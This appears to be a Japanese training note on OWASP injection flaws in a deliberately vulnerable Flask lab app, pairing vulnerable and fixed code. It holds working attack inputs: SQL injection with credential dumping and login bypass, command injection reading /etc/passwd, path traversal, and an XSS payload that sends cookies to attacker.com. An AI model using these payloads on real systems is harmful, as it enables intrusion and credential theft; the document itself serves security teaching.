# A03: Injection（インジェクション）

## 概要
- **OWASP参照**: https://owasp.org/Top10/A03_2021-Injection/
- **CWE**: CWE-89 (SQLi), CWE-79 (XSS), CWE-78 (OS Command Injection), CWE-22 (Path Traversal)
- **リスクレベル**: Critical

## 脆弱性の場所

### SQL Injection in Search
- **ファイル**: `blueprints/search.py` — f-string SQL
- **grepパターン**: `grep -n "f\"SELECT" blueprints/search.py`

### SQL Injection in Login
- **ファイル**: `blueprints/auth.py` — 認証バイパス
- **grepパターン**: `grep -n "f\"SELECT" blueprints/auth.py`

### Stored XSS in Board
- **ファイル**: `templates/board/detail.html` — `| safe` フィルタ
- **grepパターン**: `grep -rn "| safe" templates/board/`

### Reflected XSS in Search
- **ファイル**: `templates/search/results.html` — `| safe` フィルタ

### Command Injection in Ping/NSLookup
- **ファイル**: `blueprints/tools.py` — `shell=True`
- **grepパターン**: `grep -n "shell=True" blueprints/tools.py`

### Directory Traversal
- **ファイル**: `blueprints/files.py` — パス検証なし

## ブラックボックステスト

### SQL Injection（検索）
```bash
sqlmap -u "http://target:5000/search?q=test" --dbs --batch
curl "http://target:5000/search?q=' UNION SELECT null,username,password,null,null,null,null FROM users--"
```

### SQL Injection（ログイン認証バイパス）
```bash
curl -X POST http://target:5000/login -d "username=admin' OR '1'='1' --&password=anything"
```

### Stored XSS（掲示板）
```
投稿内容: <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>
```

### Reflected XSS（検索）
```
http://target:5000/search?q=<script>alert(document.cookie)</script>
```

### Command Injection
```bash
curl -X POST http://target:5000/tools/ping -d "host=127.0.0.1; cat /etc/passwd"
curl -X POST http://target:5000/tools/ping -d "host=127.0.0.1; id; whoami"
```

### Directory Traversal
```bash
curl "http://target:5000/files/download?path=../../../etc/passwd"
curl "http://target:5000/files/download?path=../../config.py"
```

## 脆弱なコード

```python
# search.py
sql = f"SELECT * FROM posts WHERE title LIKE '%{q}%'"

# tools.py
cmd = f"ping -c 3 {host}"
subprocess.run(cmd, shell=True, ...)

# files.py
full_path = os.path.join(DATA_DIR, filepath)
```

## 修正済みコード

```python
# パラメータ化クエリ
sql = "SELECT * FROM posts WHERE title LIKE %s"
results = query_db(sql, (f'%{q}%',))

# subprocessリスト形式
subprocess.run(["ping", "-c", "3", host], capture_output=True, text=True)

# パス正規化と検証
real_path = os.path.realpath(os.path.join(DATA_DIR, filepath))
if not real_path.startswith(os.path.realpath(DATA_DIR)):
    abort(403)
```

```html
<!-- XSS修正: | safe を削除 -->
{{ post.content }}  <!-- 自動エスケープが有効 -->
```

## セキュリティ原則
- **パラメータ化クエリを使用する**
- **subprocess はリスト形式で実行する**
- **Jinja2の自動エスケープを無効化しない**
- **ファイルパスは正規化して検証する**
